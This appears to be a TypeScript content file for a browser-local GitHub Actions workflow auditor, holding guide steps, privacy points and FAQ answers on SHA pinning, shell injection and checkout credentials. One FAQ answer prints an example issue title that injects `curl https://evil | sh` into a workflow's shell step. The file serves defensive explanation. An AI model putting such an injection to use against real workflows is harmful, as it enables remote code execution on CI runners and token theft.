import type { FaqItem } from '../../components/FaqAccordion'
import type { GuideStep } from '../../components/ToolGuide'

export const STEPS: GuideStep[] = [
  {
    title: 'Paste any .github/workflows/*.yml file',
    body: 'Drop or paste workflow YAML locally without granting GitHub OAuth tokens or uploading proprietary CI configs.',
  },
  {
    title: 'Inspect supply-chain, injection & permission risks',
    body: 'Flag unpinned mutable @v4/@main tags, pull_request_target PR checkouts, shell script injection, missing permissions blocks, and persist-credentials leaks.',
  },
  {
    title: 'Copy SHA resolver script & least-privilege fixes',
    body: 'Use the generated gh CLI resolver snippet and copy-ready YAML patches to harden CI pipelines in minutes.',
  },
]

export const PRIVACY_INTRO =
  'Audit private CI/CD deployment workflows locally in your browser with zero GitHub app installations or SaaS dashboards.'

export const PRIVACY_POINTS = [
  '100% browser-local YAML line & indentation analyzer — private runner names and job steps stay offline',
  'Detects mutable tag supply-chain risk (`uses: owner/action@v4`) + emits `gh api` SHA resolver commands',
  'Catches `${{ github.event.* }}` shell injection and dangerous `pull_request_target` fork checkouts',
  'Pairs directly with our SBOM Viewer & CSP Builder for complete release security',
]

export const FAQ_ITEMS: FaqItem[] = [
  {
    question: 'Why is pinning GitHub Actions to a commit SHA safer than @v4 tags?',
    answer:
      'Git tags like `@v4` can be deleted and forcefully re-pointed to malicious commits if an upstream maintainer account or CI token is compromised. A full 40-character commit SHA is cryptographically immutable.',
  },
  {
    question: 'How do attackers exploit `${{ github.event.issue.title }}` inside `run:`?',
    answer:
      'GitHub evaluates `${{ ... }}` before passing the script to bash. An attacker opening an issue or PR titled `"; curl https://evil | sh #"` escapes the command directly unless you pass values via `env:` first.',
  },
  {
    question: 'What does `persist-credentials: false` on actions/checkout prevent?',
    answer:
      'By default, checkout writes the workflow GITHUB_TOKEN into `.git/config`, allowing compromised build dependencies or scripts to read it. Setting `persist-credentials: false` drops the token immediately after cloning.',
  },
]
